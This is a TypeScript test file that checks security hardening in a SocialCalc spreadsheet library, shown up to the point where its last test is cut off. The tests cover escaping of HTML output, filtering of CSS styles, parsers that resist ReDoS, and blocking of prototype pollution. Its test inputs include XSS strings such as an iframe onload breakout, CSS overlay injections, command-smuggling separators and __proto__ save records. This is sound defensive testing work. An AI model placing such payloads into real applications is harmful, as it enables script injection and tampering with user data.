import { createSocialCalcFactory } from '../src/socialcalc.bundled.js';
import { describe, expect, it, vi } from 'vitest';
import {
  HeadlessSpreadsheet,
  HtmlSizeError,
  createSpreadsheet,
  csvToSave,
  loadSocialCalc,
  newSocialCalcNamespace,
} from '../src/index.js';

const SC = loadSocialCalc() as unknown as {
  Sheet: new () => { cells: Record<string, Record<string, unknown>> };
  FormatValueForDisplay: (sheet: unknown, value: unknown, coord: string) => string;
  FormatNumber: {
    formatNumberWithFormat: (value: number | string, format: string, currency: string) => string;
    formatTextWithFormat: (value: string, format: string) => string;
    parse_format_string: (definitions: unknown, format: string) => void;
    format_definitions: Record<string, unknown>;
  };
  FormatCellForExport: (sheet: unknown, cell: unknown, coord: string) => string;
  ConvertSaveToOtherFormat: (save: string, format: string) => string;
  special_chars: (text: string) => string;
  SafeFormatStyle: (style: string) => string;
  DetermineValueType: (value: string) => { value: unknown; type: string };
  LoadEditorSettings: (editor: SavedEditor, settings: string, flags?: unknown) => void;
  OffsetFormulaCoords: (formula: string, coloffset: number, rowoffset: number) => string;
  AdjustFormulaCoords: (
    formula: string,
    col: number,
    coloffset: number,
    row: number,
    rowoffset: number,
  ) => string;
  ReplaceFormulaCoords: (formula: string, movedto: Record<string, string>) => string;
  coordToCr: (coord: string) => { row: unknown; col: unknown };
  Popup: {
    Controls: Record<string, { type: string; data: Record<string, unknown> }>;
    Types: { ColorChooser: { MakeCustom: (type: string, id: string) => string } };
  };
  Formula: {
    StoreIoEventFormula: (
      functionName: string,
      coord: string,
      operandReverse: { type: string; value: string }[],
      sheet: unknown,
      ioParameters: string,
    ) => void;
  };
  TableEditor: {
    prototype: {
      GetStatuslineString: (
        status: string,
        arg: unknown,
        params: Record<string, unknown>,
      ) => string;
      LoadEditorSettings: (settings: string) => void;
    };
  };
};

type SavedEditor = {
  ecell?: unknown;
  context: {
    sheetobj?: unknown;
    rowpanes?: { first: number; last: number }[];
    colpanes?: { first: number; last: number }[];
    highlights?: Record<string, string>;
  };
  range?: Record<string, unknown>;
  SettingsCallbacks: Record<string, unknown>;
};

function loadEditorSettings(settings: string): SavedEditor {
  const editor: SavedEditor = { context: {}, SettingsCallbacks: {} };
  SC.LoadEditorSettings(editor, `version:1.0\n${settings}\n`);
  return editor;
}

describe('SocialCalc runtime boundaries', () => {
  it('renders cell errors and format text as text', () => {
    const sheet = new SC.Sheet();
    sheet.cells['A1'] = { valuetype: 'e', errors: '<em>error</em>' };
    expect(SC.FormatValueForDisplay(sheet, '', 'A1')).toBe('&lt;em&gt;error&lt;/em&gt;');
    sheet.cells['A1'] = { valuetype: 'e<em>subtype</em>' };
    expect(SC.FormatValueForDisplay(sheet, '', 'A1')).toBe('&lt;em&gt;subtype&lt;/em&gt;');

    expect(SC.FormatNumber.formatNumberWithFormat(4, '"<em>"0', '')).toContain('&lt;em&gt;');
    expect(SC.FormatNumber.formatNumberWithFormat(4, '[$<em>x</em>]0', '')).toContain('&lt;em&gt;');
    expect(SC.FormatNumber.formatNumberWithFormat(4, '_x0', '')).toBe('&nbsp;4');
    expect(SC.FormatNumber.formatTextWithFormat('a', '_x@')).toBe('&nbsp;a');
    expect(SC.FormatNumber.formatNumberWithFormat(4, '[style=font-weight:bold]0', '')).toBe(
      '<span style="font-weight:bold;">4</span>',
    );
    expect(
      SC.FormatNumber.formatNumberWithFormat(
        4,
        '[style=background:url(https://example.test/x)]0',
        '',
      ),
    ).toBe('4');
    expect(
      SC.FormatNumber.formatTextWithFormat(
        'a',
        '[style=background:url(https://example.test/x)]@',
      ),
    ).toBe('a');
    expect(
      SC.FormatNumber.formatNumberWithFormat(4, '[style= color : RED ; font-weight:bold ]0', ''),
    ).toBe('<span style="color:red;font-weight:bold;">4</span>');
    expect(SC.FormatNumber.formatNumberWithFormat(4, '[style=color: ]0', '')).toBe('4');
    expect(SC.FormatNumber.formatNumberWithFormat(4, '[style=color:red ; ]0', '')).toBe('4');
    expect(SC.FormatNumber.formatTextWithFormat('<em>text</em>', '0;0;0;@')).toBe(
      '&lt;em&gt;text&lt;/em&gt;',
    );
    expect(SC.FormatNumber.formatTextWithFormat('<em>text</em>', '0;0')).toBe(
      '&lt;em&gt;text&lt;/em&gt;',
    );

    const formatted = sheet as unknown as {
      cells: Record<string, Record<string, unknown>>;
      valueformats: string[];
    };
    formatted.valueformats[1] = '0;0;0;@';
    formatted.cells['A1'] = {
      valuetype: 't',
      datavalue: '<em>text</em>',
      nontextvalueformat: 1,
    };
    expect(SC.FormatValueForDisplay(sheet, '<em>text</em>', 'A1')).toBe(
      '&lt;em&gt;text&lt;/em&gt;',
    );
    formatted.valueformats[2] = '"<em>"0';
    formatted.cells['A1'] = { valuetype: 'n', datavalue: 4, nontextvalueformat: 2 };
    expect(SC.FormatValueForDisplay(sheet, 4, 'A1')).toContain('&lt;em&gt;');
  });

  it('quotes CSV fields that contain a carriage return', () => {
    // An unquoted CR reads as a record terminator downstream (RFC 4180), so a
    // CR-filled cell would otherwise export as one row per CR. Both a loaded
    // save and a command have their CRs turned into LFs before CSV quoting.
    expect(
      SC.ConvertSaveToOtherFormat(
        'version:1.5\ncell:A1:t:a\rb\ncell:B1:t:\r\r\rx\ncell:C1:t:end\nsheet:c:3:r:1\n',
        'csv',
      ),
    ).toBe('"a\nb","\n\n\nx",end\n');
    const sheet = createSpreadsheet();
    sheet.executeCommand('set A1 text t a\rb\nset B1 formula REPT("\r",3)\nset C1 text t end');
    expect(sheet.exportCSV()).toBe('"a\nb","\n\n\n",end\n');
  });

  it('checks a format style in linear time', () => {
    const blanks = ' '.repeat(200_000);
    const started = performance.now();
    expect(SC.SafeFormatStyle(`color:red${blanks}x`)).toBe('');
    expect(SC.SafeFormatStyle(`${blanks}color${blanks}:${blanks}red${blanks}`)).toBe('color:red');
    expect(performance.now() - started).toBeLessThan(2_000);
  });

  it('keeps parsed number formats for a bounded amount of format text', () => {
    const cachedText = () =>
      Object.keys(SC.FormatNumber.format_definitions).reduce((sum, format) => sum + format.length, 0);
    let most = 0;
    for (let serial = 0; serial < 2000; serial++) {
      const format = `${';'.repeat(230)}"${String(serial).padStart(11, '0')}"`;
      expect(SC.FormatNumber.formatNumberWithFormat(4, format, '')).toBe(
        String(serial).padStart(11, '0'),
      );
      expect(SC.FormatNumber.formatNumberWithFormat(4, `0.0"${serial}"`, '')).toBe(`4.0${serial}`);
      expect(SC.FormatNumber.formatTextWithFormat('a', `@"${serial}"`)).toBe(`a${serial}`);
      most = Math.max(most, cachedText());
    }
    expect(most).toBeGreaterThan(16384);
    expect(most).toBeLessThanOrEqual(32768);
    expect(SC.FormatNumber.formatNumberWithFormat(4, '0.0"0"', '')).toBe('4.00');
    expect(SC.FormatNumber.formatNumberWithFormat(4, '0.0"0"', '')).toBe('4.00');
    for (let serial = 0; serial < 2000; serial++) {
      expect(SC.FormatNumber.formatNumberWithFormat(4, `[<0]"${serial}";[<1]0`, '')).toBe('4');
    }
  });

  it('ignores a number format longer than 255 characters', () => {
    const longest = `0.0;0;0;@"${'x'.repeat(244)}"`;
    expect(longest).toHaveLength(255);
    expect(SC.FormatNumber.formatNumberWithFormat(4, longest, '')).toBe('4.0');
    expect(SC.FormatNumber.formatNumberWithFormat('a', longest, '')).toBe(`a${'x'.repeat(244)}`);
    for (const long of [`${longest}x`, `0.0;${'-'.repeat(33_000)}`]) {
      expect(SC.FormatNumber.formatNumberWithFormat(4, long, '')).toBe('4');
      expect(SC.FormatNumber.formatNumberWithFormat('<a>', long, '')).toBe('&lt;a&gt;');
      expect(SC.FormatNumber.format_definitions[long]).toBeUndefined();
    }
  });

  it('parses a number format without case-folding or backtracking per character', () => {
    const lower = vi.spyOn(String.prototype, 'toLowerCase');
    const upper = vi.spyOn(String.prototype, 'toUpperCase');
    try {
      for (const unit of ['İ', 'gİ', '[İ]', 'aİ']) {
        SC.FormatNumber.parse_format_string({}, unit.repeat(80));
      }
      expect(lower.mock.calls.length + upper.mock.calls.length).toBeLessThan(5);
    } finally {
      lower.mockRestore();
      upper.mockRestore();
    }
    const started = performance.now();
    SC.FormatNumber.parse_format_string({}, `[$${'-'.repeat(100_000)}\n][${'<'.repeat(100_000)}\n]`);
    expect(performance.now() - started).toBeLessThan(2_000);
    expect(SC.FormatNumber.formatNumberWithFormat(0.75, 'h:mm AM/PM', '')).toBe('6:00 PM');
    expect(SC.FormatNumber.formatNumberWithFormat(0.25, 'h a/p', '')).toBe('6 a');
    expect(SC.FormatNumber.formatNumberWithFormat(4, 'gEnErAl', '')).toBe('4');
    expect(SC.FormatNumber.formatNumberWithFormat(2, '[Red][h]', '')).toBe(
      '<span style="color:#FF0000;">48</span>',
    );
  });

  it('renders status data as text', () => {
    const status = SC.TableEditor.prototype.GetStatuslineString.call(
      {
        ecell: { coord: 'A1' },
        range: { hasrange: false },
        context: { sheetobj: { attribs: { circularreferencecell: '<em>A1</em>' } } },
      },
      'startup',
      null,
      { calculating: false, command: false },
    );
    expect(status).toContain('&lt;em&gt;A1&lt;/em&gt;');
    expect(status).not.toContain('<em>A1</em>');

    const cursor = SC.TableEditor.prototype.GetStatuslineString.call(
      {
        ecell: { coord: '<em>B2</em>' },
        range: { hasrange: false },
        context: { sheetobj: { attribs: {} } },
      },
      'startup',
      null,
      { calculating: false, command: false },
    );
    expect(cursor).toBe('&lt;em&gt;B2&lt;/em&gt; &nbsp; ');
  });

  it('ignores a saved cursor or range anchor that is not a cell coordinate', () => {
    const editor: SavedEditor = { context: {}, SettingsCallbacks: {} };
    SC.LoadEditorSettings(
      editor,
      'version:1.0\necell:<em>A1</em>\nrange:<em>A1</em>:1:2:1:2\n',
      undefined,
    );
    expect(editor).toMatchObject({
      ecell: { coord: 'A1', row: 1, col: 1 },
      range: { hasrange: false },
      context: { highlights: { A1: 'cursor' } },
    });
    expect(JSON.stringify(editor)).not.toContain('<em>');

    SC.LoadEditorSettings(editor, 'version:1.0\necell:\nrange\n', undefined);
    expect(editor).toMatchObject({ ecell: { coord: 'A1' }, range: { hasrange: false } });

    SC.LoadEditorSettings(editor, 'version:1.0\necell:B2\nrange:B2:2:3:2:3\n', undefined);
    expect(editor).toMatchObject({
      ecell: { coord: 'B2', row: 2, col: 2 },
      range: { hasrange: true, anchorcoord: 'B2', top: 2, bottom: 3, left: 2, right: 3 },
      context: { highlights: { B2: 'cursor', C3: 'range' } },
    });
  });

  it.each([
    ['Col', 'set A width <em>80</em>', 'coltoresize'],
    ['Row', 'set 1 height <em>80</em>', 'rowtoresize'],
  ] as const)('renders the %s resize indicator as text', (axis, command, target) => {
    const ui = SC as unknown as {
      Parse: new (command: string) => unknown;
      ExecuteSheetCommand: (sheet: unknown, command: unknown, saveundo: boolean) => void;
      RenderContext: new (sheet: unknown) => {
        CalculateColWidthData: () => void;
        CalculateRowHeightData: () => void;
      };
      EditorMouseInfo: { editor: unknown };
      SetMouseMoveUp: () => void;
      GetSpreadsheetControlObject: () => unknown;
      ProcessEditorColsizeMouseDown: (event: unknown, element: unknown, result: unknown) => void;
      ProcessEditorRowsizeMouseDown: (event: unknown, element: unknown, result: unknown) => void;
    };
    const sheet = new SC.Sheet();
    ui.ExecuteSheetCommand(sheet, new ui.Parse(command), false);
    const context = new ui.RenderContext(sheet);
    context.CalculateColWidthData();
    context.CalculateRowHeightData();

    const shown: { innerHTML: string }[] = [];
    const listen = vi.spyOn(ui, 'SetMouseMoveUp').mockImplementation(() => {});
    const control = vi
      .spyOn(ui, 'GetSpreadsheetControlObject')
      .mockReturnValue({ spreadsheetDiv: { firstChild: { offsetHeight: 0 } } });
    ui.EditorMouseInfo.editor = {
      toplevel: {
        appendChild: (node: { innerHTML: string }) => shown.push(node),
        getBoundingClientRect: () => ({ left: 0, right: 0, top: 0, bottom: 0 }),
      },
      context,
      headposition: { left: 0, top: 0 },
      colpositions: [0, 0],
      rowpositions: [0, 0],
    };
    try {
      ui[`ProcessEditor${axis}sizeMouseDown`]({ clientX: 0, clientY: 0 }, null, { [target]: 1 });
    } finally {
      ui.EditorMouseInfo.editor = null;
      listen.mockRestore();
      control.mockRestore();
    }

    expect(shown).toHaveLength(1);
    expect(shown[0]!.innerHTML).toContain('&lt;em&gt;80&lt;/em&gt;');
    expect(shown[0]!.innerHTML).not.toContain('<em>');
  });

  it('renders a stored color as text in the custom color dialog', () => {
    const stored = '"><iframe onload="window.x=1';
    SC.Popup.Controls['color-test'] = { type: 'ColorChooser', data: { value: stored } };
    const dialog = SC.Popup.Types.ColorChooser.MakeCustom('ColorChooser', 'color-test');
    expect(dialog).toContain('value="&quot;&gt;&lt;iframe onload=&quot;window.x=1"><br><br>');
    expect(dialog).not.toContain('<iframe');
    delete SC.Popup.Controls['color-test'];
  });

  it('sends stored sheet text as literal text from the toolbar command buttons', () => {
    const ui = SC as unknown as {
      Sheet: new () => { ParseSheetSave: (save: string) => void };
      SpreadsheetControl: { prototype: { ExecuteCommand: unknown } };
      GetSpreadsheetControlObject: () => unknown;
      GetEditorCellElement: () => unknown;
      KeyboardFocus: () => void;
      SetTab: () => void;
      DoCmd: (element: unknown, command: string) => void;
      SpreadsheetControlCommentSet: () => void;
      SpreadsheetControlNamesSave: () => void;
      SpreadsheetControlNamesDelete: () => void;
    };
    const stored = '%Nerase %C all %R%S%W%H%P%%N';
    const sheet = new ui.Sheet();
    sheet.ParseSheetSave(
      `version:1.5\ncell:B1:bg:2\nsheet:c:2:r:3:color:1\ncolor:1:red;${stored}\ncolor:2:blue;${stored}\n` +
        'name:DATA::$a$1\\c$b$3\nname:CALC::=A2\\cB3\nname:BAD::A1\\cB3%N\n',
    );
    const sent: string[] = [];
    const control = {
      idPrefix: '',
      tabs: [{ name: 'edit' }],
      sheet,
      sortrange: '',
      editor: {
        range: { hasrange: false },
        ecell: { coord: 'A1', row: 1, col: 1 },
        ECellReadonly: () => true,
        EditorScheduleSheetCommands: (command: string) => sent.push(command),
      },
      ExecuteCommand: ui.SpreadsheetControl.prototype.ExecuteCommand,
    };
    const elements: Record<string, unknown> = {
      commenttext: { value: `note\n${stored}` },
      namesname: { value: 'N%N' },
      namesvalue: { value: `A1${stored}` },
      namesdesc: { value: `totals${stored}` },
      majorsort: { selectedIndex: 0, options: [{ value: 'A' }] },
      majorsortup: { checked: true },
      minorsort: { selectedIndex: 0 },
      lastsort: { selectedIndex: 0 },
    };
    vi.stubGlobal('document', { getElementById: (id: string) => elements[id] });
    vi.spyOn(ui, 'GetSpreadsheetControlObject').mockReturnValue(control);
    vi.spyOn(ui, 'GetEditorCellElement').mockReturnValue(null);
    vi.spyOn(ui, 'KeyboardFocus').mockImplementation(() => {});
    vi.spyOn(ui, 'SetTab').mockImplementation(() => {});
    try {
      ui.DoCmd(null, 'swapcolors');
      control.editor.ecell = { coord: 'B1', row: 1, col: 2 };
      ui.DoCmd(null, 'swapcolors');
      ui.SpreadsheetControlCommentSet();
      ui.SpreadsheetControlNamesSave();
      ui.SpreadsheetControlNamesDelete();
      for (const range of ['A1:B3', 'DATA', 'CALC', 'BAD', 'A1:B3 A up%Nundo', 'A1:B3 A up\nundo']) {
        control.sortrange = range;
        ui.DoCmd(null, 'dosort');
      }
    } finally {
      vi.restoreAllMocks();
      vi.unstubAllGlobals();
    }

    expect(sent).toEqual([
      `set A1 color rgb(255,255,255)\nset A1 bgcolor red;${stored}`,
      `set B1 color blue;${stored}\nset B1 bgcolor red;${stored}`,
      `set B1 comment note\\n${stored}`,
      `name define N%N A1${stored}\nname desc N%N totals${stored}`,
      'name delete N%N',
      'sort A1:B3 A up',
      'sort $A$1:$B$3 A up',
      'sort A2:B3 A up',
    ]);
  });

  it('keeps plain-text exports literal while HTML display stays escaped', () => {
    const saveWithFormat = (format: string) =>
      `version:1.5\ncell:A1:v:4:ntvf:1\nsheet:c:1:r:1\nvalueformat:1:${format}\n`;

    expect(SC.FormatNumber.formatNumberWithFormat(4, '"<b>"0', '')).toBe('&lt;b&gt;4');
    expect(SC.ConvertSaveToOtherFormat(saveWithFormat('"<b>"0'), 'csv')).toBe('<b>4\n');
    expect(SC.ConvertSaveToOtherFormat(saveWithFormat('"A&B"0'), 'tab')).toBe('A&B4\n');
    expect(SC.ConvertSaveToOtherFormat(saveWithFormat('"&lt;"0'), 'csv')).toBe('&lt;4\n');
  });

  it('formats plain-text exports without escaping and decoding each literal', () => {
    const save = (cell: string, format: string) =>
      `version:1.5\ncell:A1:${cell}:ntvf:1\nsheet:c:1:r:1\nvalueformat:1:${format}\n`;
    const escape = SC.special_chars;
    let escaped = 0;
    SC.special_chars = (text) => {
      escaped++;
      return escape(text);
    };
    try {
      expect(SC.ConvertSaveToOtherFormat(save('v:4', '"<b>"0*&[$&x]'), 'csv')).toBe('<b>4&&&&&&x\n');
      expect(SC.ConvertSaveToOtherFormat(save('vt:e#N/A:<i>&amp;', '0;0;0;"<"@'), 'tab')).toBe(
        '<<i>&amp;\n',
      );
      expect(SC.ConvertSaveToOtherFormat(save('vt:e#N/A:<i>', '0;0'), 'tab')).toBe('<i>\n');
      expect(escaped).toBe(0);

      expect(SC.FormatNumber.formatNumberWithFormat(4, '"<b>"0*&[$&x]', '')).toBe(
        '&lt;b&gt;4&amp;&amp;&amp;&amp;&amp;&amp;x',
      );
      expect(SC.FormatNumber.formatTextWithFormat('<i>', '0;0;0;"<"@')).toBe('&lt;&lt;i&gt;');
      expect(escaped).toBeGreaterThan(0);
    } finally {
      SC.special_chars = escape;
    }
  });

  it('returns to HTML escaping after a plain-text export throws', () => {
    const sheet = new SC.Sheet() as unknown as {
      attribs: Record<string, unknown>;
      valueformats: string[];
    };
    sheet.valueformats[1] = '"<b>"0';
    const cell = { valuetype: 'n', datavalue: 4, nontextvalueformat: 1 };
    const parse = SC.FormatNumber.parse_format_string;
    SC.FormatNumber.parse_format_string = () => {
      throw new Error('format parser failed');
    };
    try {
      expect(() => SC.FormatCellForExport(sheet, cell, 'A1')).toThrow('format parser failed');
    } finally {
      SC.FormatNumber.parse_format_string = parse;
    }
    expect(SC.FormatNumber.formatNumberWithFormat(4, '"<b>"0', '')).toBe('&lt;b&gt;4');
    expect(SC.FormatCellForExport(sheet, cell, 'A1')).toBe('<b>4');
  });

  it('resolves font defaults in one pass over each stored font', () => {
    const sheet = createSpreadsheet();
    sheet.executeCommand(
      [
        'set sheet defaultfont * 14pt Georgia',
        'set A1 text t x',
        'set A1 font * 12pt *',
        'set A2 text t y',
        'set A2 font italic bold * *',
        `set A3 font ${'a'.repeat(100_000)}`,
      ].join('\n'),
    );
    const started = performance.now();
    const html = sheet.createSheetHTML();
    expect(performance.now() - started).toBeLessThan(1000);
    expect(html).toContain(
      'font-style:normal;font-weight:normal;font-size:12pt;font-family:Georgia;',
    );
    expect(html).toContain('font-style:italic;font-weight:bold;font-size:14pt;font-family:Georgia;');
  });

  it('keeps stored cell formats inside their own style declarations', () => {
    const overlay = 'position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:2147483647';
    const sheet = createSpreadsheet();
    sheet.executeCommand('set A1 text t styled');
    sheet.executeCommand(`set A1 cellformat center;${overlay}`);
    sheet.executeCommand(`set A1 layout padding:1px 2px 3px 4px;vertical-align:middle;${overlay};`);
    sheet.executeCommand(`set A1 font italic bold 12pt serif;${overlay}`);
    sheet.executeCommand(`set A1 color rgb(255,0,0);${overlay}`);
    sheet.executeCommand('set A1 bgcolor rgb(255,255,0);background-image:url(data:image/png,x)');
    sheet.executeCommand(`set A1 bt 1px solid rgb(0,0,0);${overlay}`);
    sheet.executeCommand('set A2 text t nested');
    sheet.executeCommand('set A2 cellformat left{}position:fixed');
    const html = sheet.createSheetHTML();
    expect(html).toContain(
      'style="padding:1px 2px 3px 4px;vertical-align:middle;font-style:italic;font-weight:bold;' +
        'font-size:12pt;font-family:serif;color:rgb(255,0,0);background-color:rgb(255,255,0);' +
        'text-align:center;border-top:1px solid rgb(0,0,0);"',
    );
    expect(html).not.toMatch(/position|z-index|100v[wh]|background-image/);

    const saved = createSpreadsheet({
      snapshot: sheet
        .createSpreadsheetSave()
        .replace(/^cellformat:1:.*$/m, 'cellformat:1:right;position\\cfixed'),
    });
    expect(saved.createSheetHTML()).toContain('text-align:right;');
    expect(saved.createSheetHTML()).not.toContain('position');
  });

  it('classifies values without backtracking and with unchanged results', () => {
    expect(SC.DetermineValueType(' 1,234.5 ')).toEqual({ value: 1234.5, type: 'n' });
    expect(SC.DetermineValueType('1.5e3')).toEqual({ value: 1500, type: 'n' });
    expect(SC.DetermineValueType('12.5 %')).toEqual({ value: 0.125, type: 'n%' });
    expect(SC.DetermineValueType('1,234 %')).toEqual({ value: 12.34, type: 'n%' });
    expect(SC.DetermineValueType('$ 5.')).toEqual({ value: 5, type: 'n$' });
    expect(SC.DetermineValueType('-$1,234.50')).toEqual({ value: -1234.5, type: 'n$' });
    expect(SC.DetermineValueType('1,2.3.4').type).toBe('t');
    expect(SC.DetermineValueType('<b x=">">bold</B>').type).toBe('th');
    expect(SC.DetermineValueType('<a <i>x</a>').type).toBe('th');
    expect(SC.DetermineValueType('<constructor>x').type).toBe('t');
    expect(SC.DetermineValueType('<a_b>x</a_b>').type).toBe('t');
    expect(SC.DetermineValueType('</b><b>').type).toBe('t');

    const groups = '1,'.repeat(28);
    const long = 100_000;
    for (const value of [
      `${groups}x`,
      `${groups}x%`,
      `$${groups}x`,
      `${'1'.repeat(long)}x`,
      `${'1'.repeat(long)}x%`,
      `$${'1'.repeat(long)}x`,
      `$${' '.repeat(long)}x`,
      `a${' '.repeat(long)}b`,
      '<a>'.repeat(long),
      '<a'.repeat(long),
    ]) {
      expect(SC.DetermineValueType(value).type).toBe('t');
    }
  });

  it('stops an HTML export at its character limit', () => {
    const sheet = createSpreadsheet();
    sheet.executeCommand(
      `set T20 text t end\nset sheet defaultfont normal normal 12pt ${'f'.repeat(200)}`,
    );
    const html = sheet.createSheetHTML();
    expect(html.length).toBeGreaterThan(20 * 20 * 200);
    expect(sheet.createSheetHTML(html.length)).toBe(html);
    expect(() => sheet.createSheetHTML(100_000)).toThrow(HtmlSizeError);
    expect(() => sheet.createSheetHTML(0)).toThrow('HTML export exceeds resource limits');

    expect(sheet.createSheetHTML()).toBe(html);
    const plain = createSpreadsheet();
    plain.executeCommand('set T20 text t end');
    expect(plain.createSheetHTML(100_000).length).toBeLessThan(100_000);
  });

  it('exports a static table without duplicating private unformatted values in grid labels', () => {
    const sheet = createSpreadsheet();
    sheet.executeCommand('set A1 text t first');
    const table = sheet.createSheetHTML();
    expect(table).toContain('>first</td>');
    expect(table).not.toContain('aria-label="A1: first"');
    expect(table).not.toContain('role="grid"');
  });

  it('treats workbook boundaries literally and only after a line feed', () => {
    const decode = loadSocialCalc().DecodeWorkbookSave;
    if (typeof decode !== 'function') throw new Error('Missing workbook reader');
    const parts = [
      'MIME-Version: 1.0',
      'Content-Type: multipart/mixed; boundary=b.1',
      '--b.1', 'Content-type: text/plain', '',
      'sheet:One:visible:yes', 'sheet:Two:visible:yes',
      '--b.1', 'Content-type: text/plain', '',
      'first\u2028--b.1', '--bx1', 'more',
      '--b.1', 'Content-type: text/plain', '',
      'second\u2029--b.1--', '--bx1--', 'last', '--b.1--', '',
    ];
    expect(decode(parts.join('\n'))).toMatchObject({
      sheetTexts: ['first\u2028--b.1\n--bx1\nmore\n', 'second\u2029--b.1--\n--bx1--\nlast\n'],
    });
  });

  it('keeps the cycle reported by ordering until the named range is fixed', () => {
    const sheet = createSpreadsheet();
    sheet.executeCommand('set A1 value n 1\nname define N =A1:A2\nset F1 formula SUM(N)');
    sheet.executeCommand('name define N =A1:I2\nrecalc');
    expect(sheet.exportCell('F1')).toMatchObject({ errors: 'Circular reference to F1' });
    sheet.executeCommand('name define N =A1:A2\nrecalc');
    expect(sheet.exportCell('F1')).not.toHaveProperty('errors');
    expect(sheet.exportCell('F1')).toMatchObject({ datavalue: 1 });
  });

  it('shares a formula budget across conditional formats in a static export', () => {
    const sheet = createSpreadsheet();
    const fields = ['A1\\cA1100', 'formula', '', '', '', 'SUM($B$1\\c$B$1000)>0', ...Array(8).fill(0)];
    sheet.executeCommand(`set B1:B1000 value n 1\nset A1100 value n 1\ncondfmt add 1 ${fields.join('\t')}`);
    expect(() => sheet.createSheetHTML()).toThrow(HtmlSizeError);
    sheet.executeCommand('condfmt delete 1');
    expect(sheet.createSheetHTML()).toContain('id="cell_A1100"');
  });

  it('hands the markup of each cell to confineCell as a string of its own', () => {
    const sheet = createSpreadsheet();
    sheet.executeCommand('set A1 text th a</td>\nset B1 constant th 0 0\nset C1 text t <b>');
    const confined = sheet.createSheetHTML(Infinity, (cell) => `[${cell.replace('</td>', '')}]`);
    expect(confined).toMatch(/>\[a\]<\/td>\n<td [^>]*>\[0\]<\/td>\n<td [^>]*>\[&lt;b&gt;\]<\/td>/);
    expect(sheet.createSheetHTML()).toContain('>a</td></td>');
  });

  it('ignores malformed saved cell coordinates without affecting other sheets', () => {
    const seed = createSpreadsheet().createSpreadsheetSave();
    const incoming = seed.replace('sheet:c:1:r:1\n', 'sheet:c:1:r:1\ncell:__proto__:e:foreign\n');
    const sheet = createSpreadsheet({ snapshot: incoming });
    expect(sheet.createSpreadsheetSave()).not.toContain('cell:__proto__');
    expect(Object.hasOwn(Object.prototype, 'errors')).toBe(false);

    const separate = createSpreadsheet();
    separate.executeCommand('set A1 text t intact');
    expect(separate.exportCSV()).toBe('intact\n');
  });

  it('records only cell coordinates as formula trigger cells', () => {
    const sheet = new SC.Sheet() as unknown as { ioEventTree: Record<string, unknown> };
    expect(Object.getPrototypeOf(sheet.ioEventTree)).toBeNull();
    for (const value of ['__proto__', 'constructor', 'B7!OTHER', '$B$7']) {
      const operands = [{ type: 'coord', value }];
      SC.Formula.StoreIoEventFormula('COPYVALUE', 'A2', operands, sheet, 'EventTree');
    }
    SC.Formula.StoreIoEventFormula(
      'COPYVALUE',
      'A3',
      [{ type: 'range', value: 'B7|B8|' }],
      sheet,
      'EventTree',
    );
    expect(Object.keys(sheet.ioEventTree)).toEqual(['B7', 'B8']);
    expect(Object.getPrototypeOf(sheet.ioEventTree['B7'])).toBeNull();
    expect(sheet.ioEventTree['B7']).toEqual({ A2: 'A2', A3: 'A3' });
    expect(sheet.ioEventTree['B8']).toEqual({ A3: 'A3' });
    expect(Object.hasOwn(Object.prototype, 'A2')).toBe(false);
  });

  it('keeps formula operand kinds and record separators out of stored value types', () => {
    const seed = createSpreadsheet().createSpreadsheetSave();
    const incoming = seed.replace(
      'sheet:c:1:r:1\n',
      'sheet:c:2:r:1\ncell:A1:vt:coord:__proto__\ncell:B1:vt:nd:45000\n',
    );
    const loaded = createSpreadsheet({ snapshot: incoming }).createSpreadsheetSave();
    expect(loaded).toContain('cell:A1:vt:e#VALUE!:__proto__');
    expect(loaded).toContain('cell:B1:vt:nd:45000');

    const sheet = createSpreadsheet();
    sheet.executeCommand(
      [
        'set AA1 value n 1',
        'set AB1 text coord __proto__',
        'set AC1 text range A1|A3000000|',
        'set AD1 constant name 1 x',
        'set AE1 text th <b>kept</b>',
        'set A2 formula COPYVALUE(VLOOKUP(1,AA1:AB1,2),AC1,AD1)',
        'set A3 formula COPYVALUE(VLOOKUP(1,AA1:AC1,3),AC1,AD1)',
        'set A4 formula 1+1',
      ].join('\n'),
    );
    const save = sheet.createSpreadsheetSave();
    expect(save).toContain('cell:AB1:vt:e#VALUE!:__proto__');
    expect(save).toContain('cell:AC1:vt:e#VALUE!:A1|A3000000|');
    expect(save).toContain('cell:AD1:vtc:e#VALUE!:1:x');
    expect(save).toContain('cell:AE1:vt:th:<b>kept</b>');
    expect(Object.hasOwn(Object.prototype, 'A2')).toBe(false);
    expect(sheet.exportCell('A4')).toMatchObject({ datavalue: 2 });

    const withSep = createSpreadsheet({
      snapshot: seed.replace(
        'sheet:c:1:r:1\n',
        'sheet:c:1:r:3\ncell:A1:vt:tx\rcell:Z99\ncell:A3:vtc:nd\rcol:45000:2023-03-15\n',
      ),
    });
    withSep.executeCommand('set B1 formula A1\nset C1 text t:q hello\nset D1 constant n:$ 5 $5\nset E1 text th kept');
    const sepSave = withSep.createSpreadsheetSave();
    expect(sepSave).toContain('cell:A1:vt:e#VALUE!:Z99');
    expect(sepSave).toContain('cell:A3:vtc:e#VALUE!:45000:2023-03-15');
    expect(sepSave).toContain('cell:B1:vtf:e#VALUE!:Z99:A1');
    expect(sepSave).toContain('cell:C1:vt:e#VALUE!:hello');
    expect(sepSave).toContain('cell:D1:vtc:e#VALUE!:5:$5');
    expect(sepSave).toContain('cell:E1:vt:th:kept');
    expect(sepSave).not.toContain('\r');
    expect(createSpreadsheet({ snapshot: sepSave }).createSpreadsheetSave()).toBe(sepSave);
  });

  it('parses a coordinate without keeping its text', () => {
    expect(SC.coordToCr('$AB$12')).toEqual({ row: 12, col: 28 });
    expect(SC.coordToCr('zz9')).toEqual({ row: 9, col: 702 });
    expect(SC.coordToCr('AAA1')).toEqual({ row: 1, col: 0 });
    expect(SC.coordToCr('constructor')).toEqual({ row: 0, col: 0 });
    for (const table of Object.values(SC)) {
      if (table && typeof table === 'object') expect(Object.hasOwn(table, '$AB$12')).toBe(false);
    }
    const sheet = createSpreadsheet();
    sheet.executeCommand('set A1 formula A1000+$B$2000+C1\ninsertrow A2\ninsertrow A2');
    const cells = sheet.exportCells() as Record<string, { formula: string }>;
    expect(cells['A1']?.formula).toBe('A1002+$B$2002+C1');
  });

  it('finds cross-sheet references among names that are not references', () => {
    const ss = createSpreadsheet();
    ss.executeCommand(
      [
        'set A1 formula localname+SUM(B1:B2)',
        'set A2 formula localname+bare.room_1!B2+"text"',
        'set A3 formula "quoted room"!B2&"not a room"',
        "set A4 formula 'single room'!B2+bare.room_1!C3",
      ].join('\n'),
    );
